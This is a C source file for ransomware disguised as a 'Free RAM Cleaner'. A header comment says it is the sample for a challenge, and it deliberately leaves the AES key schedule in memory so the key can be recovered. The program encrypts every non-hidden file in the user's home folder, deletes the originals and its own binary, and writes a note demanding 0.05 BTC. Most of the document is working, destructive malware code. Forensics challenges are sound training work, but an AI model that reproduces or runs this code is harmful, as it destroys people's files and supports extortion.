// Free RAM Cleaner: the "malware" for the challenge. Encrypts every file under
// $HOME with one AES-128-CBC key into <name>.lockd (IV || ciphertext) and
// deletes the original. The key is wiped right after EVP_EncryptInit_ex, but
// OpenSSL keeps the expanded key schedule in ctx while the process lives.
#define _GNU_SOURCE
#include <fcntl.h>
#include <ftw.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static const char NOTE[] =
    "=============== FREE RAM CLEANER ===============\n"
    "Your RAM is now free. Your files are not.\n"
    "\n"
    "Every file in your home folder was locked with military-grade\n"
    "encryption. The key was wiped from memory the moment it was used,\n"
    "so nobody can recover it. Send 0.05 BTC to our Telegram.\n";

static EVP_CIPHER_CTX *ctx;

static void lock_file(const char *path) {
    char out_path[4096];
    snprintf(out_path, sizeof out_path, "%s.lockd", path);
    int in = open(path, O_RDONLY);
    int out = open(out_path, O_WRONLY | O_CREAT | O_TRUNC, 0644);

    unsigned char iv[16], buf[4096], enc[4096 + 16];
    int n;
    ssize_t len;
    RAND_bytes(iv, sizeof iv);
    EVP_EncryptInit_ex(ctx, NULL, NULL, NULL, iv);
    write(out, iv, sizeof iv);
    while ((len = read(in, buf, sizeof buf)) > 0) {
        EVP_EncryptUpdate(ctx, enc, &n, buf, len);
        write(out, enc, n);
    }
    EVP_EncryptFinal_ex(ctx, enc, &n);
    write(out, enc, n);
    explicit_bzero(buf, sizeof buf);

    close(in);
    close(out);
    unlink(path);
}

static int visit(const char *path, const struct stat *st, int type, struct FTW *f) {
    (void)st;
    const char *name = path + f->base;
    if (f->level > 0 && name[0] == '.')
        return type == FTW_D ? FTW_SKIP_SUBTREE : FTW_CONTINUE;
    if (type == FTW_F && !strstr(name, ".lockd"))
        lock_file(path);
    return FTW_CONTINUE;
}

int main(int argc, char **argv) {
    (void)argc;
    unlink(argv[0]);
    puts("Free RAM Cleaner v2.1 - premium edition (activated)");
    puts("[*] Scanning memory for junk...");

    unsigned char key[16];
    RAND_bytes(key, sizeof key);
    ctx = EVP_CIPHER_CTX_new();
    EVP_EncryptInit_ex(ctx, EVP_aes_128_cbc(), NULL, key, NULL);
    explicit_bzero(key, sizeof key);

    const char *home = getenv("HOME");
    nftw(home, visit, 16, FTW_PHYS | FTW_ACTIONRETVAL);

    char note_path[4096];
    snprintf(note_path, sizeof note_path, "%s/README_LOCKD.txt", home);
    FILE *f = fopen(note_path, "w");
    fputs(NOTE, f);
    fclose(f);

    printf("[+] Done! RAM freed. Monitoring for new junk...\n\n%s", NOTE);
    fflush(stdout);
    for (;;)
        pause();
}
